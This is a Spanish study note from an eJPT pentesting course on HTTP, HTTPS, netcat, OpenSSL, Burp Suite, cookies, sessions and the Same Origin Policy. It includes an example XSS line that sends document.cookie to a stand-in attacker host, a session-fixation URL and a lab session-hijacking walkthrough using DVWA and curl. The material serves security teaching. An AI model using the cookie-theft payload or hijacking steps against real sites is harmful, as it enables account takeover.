---
title: "Aplicaciones Web"
aliases:
  - "Web Applications"
  - "eJPT - Aplicaciones Web"
course: eJPT
module: "Prerrequisitos de Pentesting"
type: note
tags:
  - ine/ejpt/prerequisites
  - ine/ejpt/webapp
  - tipo/note
lang: es
---

# Aplicaciones Web

> **Navegación:** [Inicio](../../README.md) › [eJPT](../README.md) › [Prerrequisitos de Pentesting](README.md)

* Las **`aplicaciones web`** (*web applications*) son programas que se ejecutan en servidores web y son accesibles mediante navegadores web.
* El ecosistema de las aplicaciones web es heterogéneo, ya que cada aplicación puede desarrollarse de formas muy distintas para cumplir exactamente la misma tarea.
* Esta gran flexibilidad en el desarrollo también otorga mayor margen para escribir código inseguro e introducir fallos.
## Fundamentos del Protocolo HTTP

> [!info] Uso en Pentesting
>
> * Capacidad para _explotar_ aplicaciones web y encontrar _vulnerabilidades_ en servidores y servicios web
> * La tecnología de aplicaciones web también se utiliza ampliamente en aplicaciones de escritorio y móviles

**`HTTP`** (**H**yper**T**ext **T**ransfer **P**rotocol) es uno de los protocolos de capa de aplicación más utilizados en Internet, construido sobre TCP.

* Es el **protocolo cliente-servidor** empleado para transferir páginas web y datos de aplicaciones web.
* Es un protocolo **sin estado** (*stateless*).
* El cliente (un navegador web) se conecta a un servidor web (normalmente Microsoft IIS, Apache HTTP Server u otros) enviando **peticiones HTTP** (*requests*) y recibiendo **respuestas HTTP** (*responses*).
* Primero se establece una conexión TCP y, a continuación, se envían los mensajes HTTP.

![Petición HTTP - imagen por hpbn.co](assets/image-20220407181153473.png)

### Peticiones HTTP (*HTTP Requests*)

| _Estructura de un mensaje HTTP_ |
| ------------------------------- |
| "**Start line**\r\n"            |
| "**Headers**\r\n"               |
| "\r\n"                          |
| "**Message Body**\r\n"          |

* Los caracteres **`"\r\n"`** (retorno de carro y salto de línea) se utilizan para delimitar las líneas en HTTP.
* Cada *start-line* contiene 3 elementos:

    1. Un `método HTTP` (verbo) que indica el tipo de petición, como: `GET`, `PUT`, `POST`, `HEAD`, `OPTIONS`.
    2. El `request target` (URL/ruta), que especifica el recurso que solicita el navegador.
    3. La _versión del protocolo_ (`HTTP/1.x`), que define la estructura del resto del mensaje e indica al servidor cómo comunicarse con el navegador.

    ```http
    GET / HTTP/1.1
    ```
* Cada cabecera (*header*) se representa en una sola línea, compuesta por una cadena de texto seguida de dos puntos (**:**) y un valor:

    * _Header-name: value_

    ```http
    Host: example.com
    Upgrade-Insecure-Requests: 1
    User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/92.0.4515.131 Safari/537.36
    Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
    Accept-Encoding: gzip, deflate
    Accept-Language: en-US,en;q=0.9
    Connection: close
    
    (body)
    ```

    * El valor de `Host` se obtiene de la URI (**U**niform **R**esource **I**dentifier) del recurso.
    * `User-Agent`: revela el software cliente que emite la petición (Chrome, Safari, Firefox, aplicación móvil, etc.) y la versión del sistema operativo.
    * `Accept`: tipo de documento esperado.

### Respuestas HTTP (*HTTP Responses*)

El servidor web _procesa la petición y devuelve una respuesta HTTP_ al cliente:

* La línea inicial, denominada **`status-line`**, contiene la versión del protocolo, un código de estado (*status code*) y un texto de estado (*status text*).
* Las cabeceras HTTP siguen el mismo formato anterior, aunque pueden aparecer distintas cabeceras como:
  * `Cache-Control`: informa al cliente sobre el almacenamiento en caché del contenido (ahorra ancho de banda).
  * `Content-Type`: indica al cliente cómo interpretar el cuerpo del mensaje.
  * `Server`: cabecera que identifica el software del servidor web en ejecución (muy útil en *pentesting*).
  * `Content-Length`: longitud en bytes del cuerpo del mensaje.
* El `body` (cuerpo) está separado de las cabeceras por dos saltos de línea (`\r\n\r\n`).

```http
HTTP/1.1 200 OK
Accept-Ranges: bytes
Age: 259261
Cache-Control: max-age=604800
Content-Type: text/html; charset=UTF-8
Date: Thu, 07 Apr 2022 17:07:05 GMT
Etag: "3147526947"
Expires: Thu, 14 Apr 2022 17:07:05 GMT
Last-Modified: Thu, 17 Oct 2019 07:18:26 GMT
Server: ECS (dcb/7EA5)
Vary: Accept-Encoding
X-Cache: HIT
Content-Length: 1256
Connection: close

<!doctype html>
<html>
...
</html>
```

* _Ejemplo de Petición / Respuesta HTTP_

![](assets/image-20220407192415082.png)

* Códigos de estado comunes:

|       Código de estado        | Significado                                                                                                                                                                                          |
| :---------------------------: | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
|           **200** OK          | La petición se completó con éxito (_**Códigos de éxito 2xx**_)                                                                                                                                       |
|   **301** Moved Permanently   | Al recurso objetivo se le ha asignado una nueva URI permanente (_**Códigos de redirección 3xx**_)                                                                                                    |
|         **302** Found         | El recurso objetivo reside temporalmente bajo una URI diferente (Códigos de redirección 3xx)                                                                                                         |
|       **403** Forbidden       | El servidor comprendió la petición pero rechaza autorizarla; el cliente no tiene privilegios suficientes (_**Códigos de error del cliente 4xx**_)                                                      |
|       **404** Not Found       | El servidor de origen no encontró una representación actual para el recurso objetivo o no desea revelar que existe (Códigos de error del cliente 4xx)                                                |
| **500** Internal Server Error | El servidor encontró una condición inesperada que le impidió completar la petición (_**Códigos de error del servidor 5xx**_)                                                                         |
|      **502** Bad Gateway      | El servidor, actuando como *gateway* o *proxy*, recibió una respuesta inválida de un servidor ascendente al intentar cumplir la petición (Códigos de error del servidor 5xx)                         |

> [!tip] Nota clave
> Para información más detallada, consulta el [RFC 9110 - HTTP Semantics](https://httpwg.org/specs/rfc9110.html).

## Fundamentos del Protocolo HTTPS

HTTP (un protocolo en texto plano) puede protegerse añadiendo una capa de **cifrado** mediante un _protocolo criptográfico_ como SSL/TLS.

**`HTTPS`** (*HTTP Secure*) es el método para ejecutar HTTP sobre SSL/TLS.

* Esta capa de cifrado protege los datos intercambiados entre el cliente y el servidor, pero _no protege contra fallos en la aplicación web_. Los ataques de XSS y SQLi seguirán funcionando.
* Proporciona **confidencialidad**, **protección de integridad** y **autenticación** al protocolo HTTP.
* La comunicación en la capa de aplicación no puede ser interceptada (*sniffed*) ni alterada por un atacante.
* Un usuario puede capturar e inspeccionar el tráfico de red, pero no podrá ver las cabeceras HTTP, el cuerpo, el dominio objetivo ni los datos intercambiados.
  * La dirección IP y el puerto de destino sí son visibles.
  * DNS (u otros protocolos similares) puede revelar qué dominio intenta resolver el usuario.

![TLS Handshake - imagen por hpbn.co](assets/image-20220411201109560.png)

> [!tip] Nota clave
> Consulta el libro [High Performance Browser Networking](https://hpbn.co/transport-layer-security-tls/) para profundizar en este tema.

## Herramientas de Línea de Comandos y GUI

### Netcat

**`netcat`** o **`nc`** es una herramienta que lee y escribe datos a través de conexiones de red (por ejemplo, abriendo una conexión *raw* a un puerto de servicio) utilizando los protocolos TCP o UDP.

* Se considera la navaja suiza de las herramientas de red.
* Se utiliza para depurar y monitorizar conexiones de red, escanear puertos abiertos, transferir datos, escuchar conexiones entrantes (*reverse shells*) y mucho más.

**`nc -h`**

![](assets/image-20220411221502839.png)

* Establecer una conexión con un servidor y comunicarse vía HTTP:

> * **`nc -v example.com 80`**
>
> ```bash
> $ nc -v example.com 80
> Warning: inverse host lookup failed for 93.184.216.34: Unknown host
> example.com [93.184.216.34] 80 (http) open
> GET / HTTP/1.1			# Petición de entrada
> Host: example.com		# 2 líneas \r\n después de esta línea
>
> HTTP/1.1 200 OK			# Respuesta - línea de estado
> Accept-Ranges: bytes
> Age: 414218
> Cache-Control: max-age=604800
> Content-Type: text/html; charset=UTF-8
> Date: Mon, 11 Apr 2022 20:05:16 GMT
> Etag: "3147526947"
> Expires: Mon, 18 Apr 2022 20:05:16 GMT
> Last-Modified: Thu, 17 Oct 2019 07:18:26 GMT
> Server: ECS (dcb/7F84)
> Vary: Accept-Encoding
> X-Cache: HIT
> Content-Length: 1256
>
> <!doctype html>
> <html>
> <head>
>     ...
> </head>
>
> <body>
> ...
> </body>
> </html>
> ```
>
> * **`nc -v my.ine.com 80`**
>
> ```bash
> $ nc -v my.ine.com 80                                                     
> DNS fwd/rev mismatch: my.ine.com != server-108-138-36-10.muc50.r.cloudfront.net
> DNS fwd/rev mismatch: my.ine.com != server-108-138-36-101.muc50.r.cloudfront.net
> DNS fwd/rev mismatch: my.ine.com != server-108-138-36-96.muc50.r.cloudfront.net
> DNS fwd/rev mismatch: my.ine.com != server-108-138-36-29.muc50.r.cloudfront.net
> my.ine.com [108.138.36.10] 80 (http) open
> GET / HTTP/1.1			# Petición de entrada
> Host: my.ine.com		# 2 líneas \r\n después de esta línea
>
> HTTP/1.1 301 Moved Permanently	# Respuesta - línea de estado
> Server: CloudFront
> Date: Mon, 11 Apr 2022 20:18:56 GMT
> Content-Type: text/html
> Content-Length: 183
> Connection: keep-alive
> Location: https://my.ine.com/	# La página de inicio se movió aquí
> X-Cache: Redirect from cloudfront	# Las cabeceras X- son para uso no estándar
> Via: 1.1 210c8ad3e752d602af05a2de06eb2ff8.cloudfront.net (CloudFront)
> X-Amz-Cf-Pop: MUC50-P2	
> X-Amz-Cf-Id: 7zDSRlBNtqmIjJuUwda9jFQkwxA0lzp4w0Lv3R0vNlkzdapfvQPRcQ==
>
> <html>
> <head><title>301 Moved Permanently</title></head>
> <body bgcolor="white">
> <center><h1>301 Moved Permanently</h1></center>
> <hr><center>CloudFront</center>
> </body>
> </html>
>
> HEAD / HTTP/1.1			# Petición HEAD de entrada
> Host: my.ine.com		# 2 líneas \r\n después de esta línea
>
> ...
> ```

* Comprobar si un puerto está abierto:

> * **`nc -zv HOST PORT#`**
>   * **`-z`** realiza un escaneo de puertos contra un *host* y un puerto o rango de puertos determinados.
>
> ```bash
> $ nc -zv my.ine.com 443 
> DNS fwd/rev mismatch: my.ine.com != server-143-204-98-103.fra50.r.cloudfront.net
> DNS fwd/rev mismatch: my.ine.com != server-143-204-98-77.fra50.r.cloudfront.net
> DNS fwd/rev mismatch: my.ine.com != server-143-204-98-59.fra50.r.cloudfront.net
> DNS fwd/rev mismatch: my.ine.com != server-143-204-98-6.fra50.r.cloudfront.net
> my.ine.com [143.204.98.103] 443 (https) open	# Puerto 443 abierto
> ```

### Burp Suite

**`Burp Suite`** es una plataforma integrada con interfaz gráfica para realizar pruebas de seguridad en aplicaciones web, permitiendo evaluar, mapear y analizar la superficie de ataque de la aplicación.

* Está escrita en Java y desarrollada por [PortSwigger](https://portswigger.net/).
* Puede utilizarse como servidor *proxy*, escáner, *Intruder*, *Repeater*, *Spider*, *Decoder*, *Comparer*, *Sequencer*, *Extender* y más.

Uso de la herramienta _**Repeater**_:

* Ejemplo de una petición GET al puerto 80:

![](assets/image-20220412002111740.png)

* Ejemplo de una respuesta _301 Moved Permanently_ y redirección:
  * Respuesta 301 recibida:

![](assets/image-20220412002857935.png)

* Al hacer clic en el botón **`Follow redirection`**, sigue la redirección (hacia la cabecera _Location_) de la respuesta actual sin necesidad de modificar manualmente la petición al dominio objetivo. En este caso redirigió a la página HTTPS:

![](assets/image-20220412003409074.png)

### OpenSSL

**`OpenSSL`** es un completo conjunto de herramientas (*toolkit*) para criptografía de propósito general y comunicaciones seguras, y constituye una implementación ampliamente utilizada del protocolo **T**ransport **L**ayer **S**ecurity (**TLS**).

> [!quote] Recurso recomendado
> Consulta el [OpenSSL Cookbook](https://www.feistyduck.com/library/openssl-cookbook/online/) de Ivan Ristić.

* Establecer una conexión HTTPS mediante el subcomando _**s\_client**_:
  * _El SSL handshake solo se realiza al inicio de la sesión._

> * **`openssl s_client -connect my.ine.com:443`**
>
> ```bash
> $ openssl s_client -connect my.ine.com:443
>
> CONNECTED(00000003)
> depth=2 C = US, O = Amazon, CN = Amazon Root CA 1
> verify return:1
> depth=1 C = US, O = Amazon, OU = Server CA 1B, CN = Amazon
> verify return:1
> depth=0 CN = *.ine.com
> verify return:1
> ---				# Información del certificado intercambiada
> Certificate chain
>  0 s:CN = *.ine.com
>    i:C = US, O = Amazon, OU = Server CA 1B, CN = Amazon
>  1 s:C = US, O = Amazon, OU = Server CA 1B, CN = Amazon
>    i:C = US, O = Amazon, CN = Amazon Root CA 1
>  2 s:C = US, O = Amazon, CN = Amazon Root CA 1
>    i:C = US, ST = Arizona, L = Scottsdale, O = "Starfield Technologies, Inc.", CN = Starfield Services Root Certificate Authority - G2
>  3 s:C = US, ST = Arizona, L = Scottsdale, O = "Starfield Technologies, Inc.", CN = Starfield Services Root Certificate Authority - G2
>    i:C = US, O = "Starfield Technologies, Inc.", OU = Starfield Class 2 Certification Authority
> ---
> Server certificate
> -----BEGIN CERTIFICATE-----
> ...
> -----END CERTIFICATE-----
> subject=CN = *.ine.com
>
> issuer=C = US, O = Amazon, OU = Server CA 1B, CN = Amazon
>
> ---
> No client certificate CA names sent
> Peer signing digest: SHA256
> Peer signature type: RSA-PSS
> Server Temp Key: X25519, 253 bits
> ---				# Handshake cliente-servidor
> SSL handshake has read 5463 bytes and written 376 bytes
> Verification: OK
> ---
> New, TLSv1.3, Cipher is TLS_AES_128_GCM_SHA256
> Server public key is 2048 bit
> Secure Renegotiation IS NOT supported
> Compression: NONE
> Expansion: NONE
> No ALPN negotiated
> Early data was not sent
> Verify return code: 0 (ok)
> ---
> ```
>
> * **`openssl s_client -connect HOST:PORT -debug`**: para analizar el *handshake* y la comunicación cifrada.
> * **`openssl s_client -connect HOST:PORT -state`**: para imprimir el estado del *handshake*.
> * **`openssl s_client -connect HOST:PORT -quiet`**: omite la salida informativa de `s_client`.
>
> ```bash
> $ openssl s_client -connect my.ine.com:443 -quiet
> depth=2 C = US, O = Amazon, CN = Amazon Root CA 1
> verify return:1
> depth=1 C = US, O = Amazon, OU = Server CA 1B, CN = Amazon
> verify return:1
> depth=0 CN = *.ine.com
> verify return:1
> GET / HTTP/1.1		# Petición GET enviada manualmente, igual que con nc
> Host: my.ine.com
>
> HTTP/1.1 200 OK		# Respuesta del servidor
> Content-Type: text/html
> Content-Length: 6656
> Connection: keep-alive
> Date: Tue, 12 Apr 2022 16:50:43 GMT
> Last-Modified: Mon, 11 Apr 2022 15:29:44 GMT
> ETag: "2de37bd7e8c98aff5172792c663c4881"
> Cache-Control: no-store
> x-amz-version-id: rob8do2yVAbhoKDnnTj.UcTtzRk.DTov
> Accept-Ranges: bytes
> Server: AmazonS3
> Strict-Transport-Security: max-age=31536000; includeSubdomains; preload
> Content-Security-Policy: frame-ancestors 'none';
> X-Content-Type-Options: nosniff
> X-XSS-Protection: 1; mode=block
> Referrer-Policy: same-origin
> Vary: Accept-Encoding
> X-Cache: Miss from cloudfront
> Via: 1.1 39070ec61414daba1536aa06ac19ebb0.cloudfront.net (CloudFront)
> X-Amz-Cf-Pop: MUC51-C1
> X-Amz-Cf-Id: X4re8iPqni_Dsa8p6gIiFWtCCiMWPJ1HS81oxdWJlHo1uDvDRm0ziQ==
>
> <!DOCTYPE html><html lang=en><head>
> ...
> </body></html>
> ```

* En Burp Suite, se puede marcar la opción de usar HTTPS en la _configuración del objetivo de Repeater_:
  * No se muestra el *handshake* ni el cifrado.
  * Permite centrarse en analizar la petición.

![](assets/image-20220412190752010.png)

![](assets/image-20220412191055150.png)

> [!tip] Nota clave
> Más información sobre Burp Suite en la [Documentación de PortSwigger](https://portswigger.net/burp/documentation/desktop/getting-started).

## Cookies HTTP

> [!info] Uso en pentesting
>
> - En muchas aplicaciones, la cookie de sesión **es** la identidad del usuario: quien la tiene, está autenticado.
> - Robar, fijar o forzar el envío de una cookie es la base de ataques como **XSS (robo de sesión)**, **CSRF** y **Session Fixation**.

### ¿Para qué existen?

HTTP es **stateless**: cada petición es independiente y el servidor no "recuerda" al cliente. Netscape inventó las cookies en 1994 para darle **estado**. El servidor le entrega al navegador un dato, y el navegador lo devuelve automáticamente en cada petición siguiente.

El navegador guarda las cookies en el **cookie jar**, un almacén propio separado por dominio.

### El ciclo completo

```
 Navegador                                   Servidor
    │  POST /login  (usuario + contraseña)       │
    │ ─────────────────────────────────────────► │  Valida credenciales
    │                                            │  Crea sesión: id=a1b2c3
    │  200 OK                                    │
    │  Set-Cookie: session=a1b2c3; HttpOnly...   │
    │ ◄───────────────────────────────────────── │
    │  (guarda la cookie en el cookie jar)       │
    │                                            │
    │  GET /perfil                               │
    │  Cookie: session=a1b2c3                    │
    │ ─────────────────────────────────────────► │  Busca a1b2c3 → usuario "ana"
    │  200 OK (perfil de ana)                    │
    │ ◄───────────────────────────────────────── │
```

1. **Servidor → cliente:** cabecera `Set-Cookie` (una por cookie).
2. **Cliente → servidor:** cabecera `Cookie`, con todas las cookies aplicables separadas por `;`.

```http
HTTP/1.1 200 OK
Set-Cookie: session=a1b2c3; Path=/; HttpOnly; Secure; SameSite=Lax
Set-Cookie: lang=es; Max-Age=31536000; Path=/
```

```http
GET /perfil HTTP/1.1
Host: tienda.com
Cookie: session=a1b2c3; lang=es
```

> [!note] Observa
> El cliente **solo** envía `nombre=valor`. Los atributos (`Path`, `Secure`...) nunca viajan de vuelta: son instrucciones para el navegador, no para el servidor.

### Atributos

| Atributo | Ejemplo | Qué controla |
| -------- | ------- | ------------ |
| `nombre=valor` | `session=a1b2c3` | El dato en sí (obligatorio) |
| `Expires` | `Expires=Wed, 13 Jan 2027 10:00:00 GMT` | Fecha absoluta de caducidad |
| `Max-Age` | `Max-Age=3600` | Segundos de vida. **Tiene prioridad** sobre `Expires`. `0` o negativo borra la cookie. |
| `Domain` | `Domain=tienda.com` | A qué hosts se envía |
| `Path` | `Path=/admin` | A qué rutas se envía |
| `Secure` | `Secure` | Solo se envía por HTTPS |
| `HttpOnly` | `HttpOnly` | JavaScript no puede leerla |
| `SameSite` | `SameSite=Lax` | Si se envía en peticiones originadas desde otro sitio |

**Sin `Expires` ni `Max-Age`** → es una **cookie de sesión**: se borra al cerrar el navegador.
**Con alguno de los dos** → es una **cookie persistente**.

### Alcance: `Domain`

| Cookie fijada por `tienda.com` con... | ¿Se envía a `tienda.com`? | ¿A `api.tienda.com`? | ¿A `otra.com`? |
| ------------------------------------- | :-----------------------: | :------------------: | :------------: |
| (sin `Domain`) → *host-only* | ✅ | ❌ | ❌ |
| `Domain=tienda.com` | ✅ | ✅ | ❌ |
| `Domain=otra.com` | ❌ El navegador la **rechaza**: un sitio no puede fijar cookies para otro dominio | | |

- **Omitir `Domain` es lo más restrictivo**, aunque parezca lo contrario.
- El punto inicial (`.tienda.com`) es herencia antigua: los navegadores actuales lo ignoran y lo tratan igual que `tienda.com`.

> [!warning] Pentesting
> Una cookie con `Domain=tienda.com` también llega a **todos** los subdominios. Si tomas control de `blog-viejo.tienda.com` (por ejemplo, con un *subdomain takeover*), recibes las cookies de sesión del dominio principal y además puedes **fijar** cookies para él.

### Alcance: `Path`

Con `Path=/admin`:

| URL solicitada | ¿Se envía? |
| -------------- | :--------: |
| `/admin` | ✅ |
| `/admin/usuarios` | ✅ |
| `/administrador` | ❌ (no es subruta) |
| `/` | ❌ |

> `Path` **no es una barrera de seguridad**. Una página en `/` puede abrir un `<iframe>` hacia `/admin` y leer sus cookies si el origen es el mismo. Solo sirve para organizar.

### Flags de seguridad

| Flag | Protege contra | Sin él... |
| ---- | -------------- | --------- |
| `HttpOnly` | Robo vía **XSS** | `fetch('//atacante.com/?c='+document.cookie)` se lleva la sesión |
| `Secure` | Intercepción en red (**MITM**) | La cookie viaja en claro si el usuario entra por `http://` |
| `SameSite` | **CSRF** | Otro sitio puede hacer peticiones que incluyen la cookie de la víctima |

**Valores de `SameSite`:**

| Valor | Comportamiento |
| ----- | -------------- |
| `Strict` | Nunca se envía en peticiones originadas desde otro sitio, ni siquiera al hacer clic en un enlace |
| `Lax` | Se envía en navegación de primer nivel con `GET` (clic en enlace), pero no en `POST`, `<img>`, `<iframe>` ni `fetch` cruzados. **Es el valor por defecto en Chrome** si no se especifica. |
| `None` | Se envía siempre. **Exige `Secure`.** Lo usan los rastreadores de publicidad (ver el ejemplo de outbrain). |

> [!tip] Lo que `HttpOnly` NO hace
> No impide el XSS. El atacante no puede *leer* la cookie, pero sí puede hacer peticiones desde el navegador de la víctima, y estas llevan la cookie automáticamente.

### Prefijos de cookie

| Prefijo | Requisitos que el navegador impone |
| ------- | ---------------------------------- |
| `__Secure-` | Debe tener `Secure` |
| `__Host-` | `Secure`, `Path=/` y **sin** `Domain` (host-only). Es la forma más estricta. |

```http
Set-Cookie: __Host-session=a1b2c3; Path=/; Secure; HttpOnly; SameSite=Strict
```

### Analizando el ejemplo real

```http
Set-Cookie: obuid=9f0fec5b-...; Max-Age=7776000; Expires=Wed, 13 Jul 2022 18:30:56 GMT;
            Path=/; Domain=.outbrain.com; SameSite=None; Secure
```

| Parte | Lectura |
| ----- | ------- |
| `obuid=9f0f...` | Identificador único de usuario (UUID) |
| `Max-Age=7776000` | 90 días (7 776 000 ÷ 86 400). Gana sobre `Expires`. |
| `Domain=.outbrain.com` | Se envía a `outbrain.com` y a todos sus subdominios |
| `SameSite=None; Secure` | Se envía aunque estés en otro sitio → **cookie de rastreo de terceros** |
| Falta `HttpOnly` | JavaScript puede leerla (aceptable aquí: no es una sesión) |

### Checklist de pentesting

- [ ] ¿La cookie de sesión tiene `HttpOnly`, `Secure` y `SameSite`?
- [ ] ¿Usa `Domain` innecesariamente amplio?
- [ ] ¿El valor es predecible (secuencial, base64 de `usuario:rol`, hash débil)?
- [ ] ¿El ID de sesión **cambia** después del login? (Si no cambia → Session Fixation)
- [ ] ¿Se invalida en el servidor al hacer logout, o sigue funcionando si la reutilizas?
- [ ] ¿Hay datos manipulables en la cookie (`role=user`, `isAdmin=false`)?

```bash
# Ver las cookies que fija un sitio
curl -sI https://tienda.com | grep -i set-cookie

# Enviar una cookie manualmente
curl -b "session=a1b2c3" https://tienda.com/perfil
```

```javascript
// En la consola del navegador: solo verás las cookies SIN HttpOnly
document.cookie
```

> [!tip] Nota clave
> Para información más detallada sobre el formato y uso de cookies, consulta el [RFC 6265 - HTTP State Management Mechanism](https://datatracker.ietf.org/doc/html/rfc6265).

## Sesiones (*Sessions*)

> [!info] Uso en pentesting
> Quien tiene el *session ID* de un usuario **es** ese usuario para el servidor. No necesita su contraseña. Por eso robar, adivinar o fijar el ID es uno de los objetivos principales al atacar una aplicación web.

### Cookies vs. sesiones: ¿dónde vive el estado?

Con cookies "puras", el **dato** viaja al cliente. Con sesiones, el dato se queda en el **servidor** y el cliente solo recibe una "llave" para encontrarlo: el **session ID** (o *token*).

| | Estado en la cookie | Estado en sesión (servidor) |
| - | ------------------- | --------------------------- |
| Lo que ve el cliente | `role=user; cart=3,7,12` | `PHPSESSID=k3j4h5g6f7d8s9a0` |
| ¿Puede manipularlo? | Sí, basta con editar la cookie | No: solo es un identificador opaco |
| Tamaño de cada petición | Crece con los datos | Siempre igual de pequeño |
| Dónde están los datos | Navegador | Memoria, archivos o BD del servidor |

```
 Navegador                          Servidor
 ┌──────────────────────────┐       ┌────────────────────────────────────┐
 │ Cookie jar               │       │ Almacén de sesiones                │
 │ PHPSESSID=k3j4h5g6f7d8s9a0 ───────► k3j4h5g6f7d8s9a0 → user=ana       │
 └──────────────────────────┘       │                     role=admin     │
                                    │                     cart=[3,7,12]  │
                                    │ x9y8z7w6v5u4t3s2 → user=luis ...   │
                                    └────────────────────────────────────┘
```

En cada petición, el servidor:

1. Lee el ID que envía el cliente.
2. Lo busca en su almacén de sesiones.
3. Recupera las variables de ese usuario (`user`, `role`...) y responde según ellas.

Por ejemplo, en PHP los datos se guardan por defecto en archivos del servidor:

```bash
$ cat /var/lib/php/sessions/sess_k3j4h5g6f7d8s9a0
user|s:3:"ana";role|s:5:"admin";
```

### ¿Cómo viaja el *session ID*?

| Medio | Ejemplo | Valoración |
| ----- | ------- | ---------- |
| **Cookie** | `Cookie: PHPSESSID=k3j4...` | ✅ Lo recomendado. Admite `HttpOnly`, `Secure` y `SameSite`. |
| Cabecera | `Authorization: Bearer eyJhbGci...` | ✅ Habitual en APIs y SPAs |
| Campo oculto de formulario | `<input type="hidden" name="sid" value="k3j4...">` | ⚠️ Antiguo. Solo sobrevive en peticiones `POST` del propio formulario. |
| **URL** (`GET`) | `/carrito.php?PHPSESSID=k3j4...` | ❌ Queda en el historial, en los logs del servidor y proxies, y en la cabecera `Referer` al seguir un enlace externo |

> [!warning] Pentesting
> Si ves el ID en la URL, prueba **Session Fixation**: envía a la víctima `https://tienda.com/login?PHPSESSID=ID_DEL_ATACANTE`. Si el servidor acepta ese ID y no lo cambia tras el login, el atacante comparte la sesión autenticada.

### "Cookie de sesión": dos significados

> [!note] No confundir
> - **Cookie de sesión (por duración):** cookie sin `Expires` ni `Max-Age`. Se borra al cerrar el navegador.
> - **Cookie de sesión (por contenido):** cookie que transporta el *session ID*.
>
> Suelen coincidir, pero no siempre. Una opción de "Recordarme" crea una cookie con el *session ID* **y** `Max-Age=2592000` (30 días): es de sesión por contenido, pero persistente por duración.

### Nombres por defecto (útil para identificar la tecnología)

| Nombre de la cookie | Tecnología |
| ------------------- | ---------- |
| `PHPSESSID` | PHP |
| `JSESSIONID` | Java (Tomcat, JBoss, Spring...) |
| `ASP.NET_SessionId` | ASP.NET |
| `connect.sid` | Node.js / Express |
| `sessionid` | Django (Python) |
| `laravel_session` | Laravel (PHP) |
| `_<app>_session` | Ruby on Rails |

> [!tip] Fingerprinting
> Un `JSESSIONID` en una aplicación que dice ser PHP ya te dice algo: quizá hay un Tomcat detrás de un proxy.

### ¿Cuándo se crea (o debería cambiar) el ID?

| Momento | Qué debería pasar |
| ------- | ----------------- |
| Primera visita | El servidor puede crear una sesión anónima (p. ej., para un carrito) |
| **Login** | **Generar un ID nuevo** y descartar el anterior. Si no lo hace → Session Fixation. |
| Cambio de privilegios (p. ej., entrar al panel admin) | Regenerar el ID |
| **Logout** | **Destruir** la sesión en el servidor, no solo borrar la cookie del navegador |
| Inactividad | Expirar tras un tiempo (*idle timeout*) |

### Ataques habituales

| Ataque | Idea | Qué revisar |
| ------ | ---- | ----------- |
| **Session Hijacking** | Robar un ID válido (XSS, sniffing, logs, `Referer`) | ¿Tiene `HttpOnly` y `Secure`? ¿Aparece en URLs? |
| **Session Fixation** | Imponer un ID conocido antes del login | ¿Cambia el ID tras autenticarse? |
| **Session Prediction** | Adivinar IDs válidos | ¿Es largo y aleatorio, o secuencial (`1001`, `1002`) o derivado de datos (`md5(usuario)`)? |
| **Logout ineficaz** | Reusar un ID después del logout | Guarda el ID, cierra sesión y repite la petición en Burp Repeater: ¿sigue funcionando? |

### Inspeccionar y manipular sesiones con DevTools

Abre las herramientas de desarrollador con `F12` o `Ctrl+Shift+I`:

| Pestaña | Para qué |
| ------- | -------- |
| **Application** (Chrome) / **Storage** (Firefox) → *Cookies* | Ver, editar o borrar cookies. Muestra las columnas `HttpOnly`, `Secure`, `SameSite` y `Expires`. |
| **Network** | Ver las cabeceras `Set-Cookie` (respuestas) y `Cookie` (peticiones) de cada intercambio |
| **Console** | `document.cookie` muestra solo las cookies **sin** `HttpOnly` |

> [!example] Práctica rápida: secuestro de sesión entre dos navegadores
> 1. Inicia sesión en una aplicación de laboratorio (p. ej., DVWA) en el navegador A.
> 2. Copia el valor de `PHPSESSID` desde *Application → Cookies*.
> 3. En el navegador B (o en una ventana privada), abre la aplicación sin iniciar sesión.
> 4. Crea o edita la cookie `PHPSESSID` con el valor copiado y recarga.
> 5. Resultado: estás autenticado como el usuario del navegador A, sin contraseña.

```bash
# Lo mismo con curl
curl -b "PHPSESSID=k3j4h5g6f7d8s9a0" http://dvwa.local/index.php
```

> [!tip] Nota clave
> Para más detalles, consulta el artículo [Beginner Guide to Understand Cookies and Session Management](https://www.hackingarticles.in/beginner-guide-understand-cookies-session-management/).

* Firefox incluye un conjunto integrado de herramientas para desarrolladores: [Firefox DevTools](https://firefox-source-docs.mozilla.org/devtools-user/index.html).

## Same Origin Policy (SOP)

**`SOP`** (**S**ame **O**rigin **P**olicy) es un mecanismo de seguridad del navegador web que restringe a los scripts de un origen el acceso a datos pertenecientes a otro origen. Por ejemplo, _impide_ que código JavaScript lea o modifique propiedades de un recurso _proveniente de un origen distinto_.

* La seguridad de las aplicaciones web se basa por completo en la *Same Origin Policy*.
* El _**dominio**_ (*hostname*), el _**puerto**_ y el _**protocolo**_ deben coincidir exactamente para que JavaScript pueda acceder a un recurso.
* SOP se aplica sobre el código efectivo de un script.
* SOP permite incrustar recursos externos mediante etiquetas HTML como `img`, `script`, `iframe`, `video`, etc., pero ningún código JS de la página podrá leer el contenido de dichos recursos.
* Existen algunas excepciones a la política del mismo origen (`location`, `length`, `replace`, entre otras).
* Las cookies suelen ser accesibles desde todos los subdominios de un sitio (lo cual técnicamente constituye un origen diferente); revisa siempre el *flag* `HttpOnly`.

> [!tip] Nota clave
> [Explicación de SOP en PortSwigger Academy](https://portswigger.net/web-security/cors/same-origin-policy)

***

## Herramienta Burp Suite

> [!info] Uso en Pentesting
>
> * Estudio y análisis del comportamiento de aplicaciones web
> * Ejecución de ataques, búsqueda y verificación de vulnerabilidades

**Burp Suite** es un **`proxy de interceptación`** (*intercepting proxy*), una herramienta que permite al usuario _analizar y modificar cualquier petición y respuesta_ intercambiada entre un cliente y un servidor HTTP.

* Otra herramienta de interceptación ampliamente utilizada es OWASP **Z**ed **A**ttack **P**roxy (**ZAP**).
* Un *intercepting proxy* NO es un *web proxy* tradicional. Los servidores *proxy* actúan como una puerta de enlace (una capa de seguridad como filtros web o *firewalls*) entre los usuarios finales y las páginas web que visitan en línea.

Burp Suite permite al usuario:

* Interceptar peticiones y respuestas entre el navegador y el servidor web
  * Las peticiones pueden interceptarse y modificarse antes de enviarse al servidor remoto
* Construir peticiones manualmente
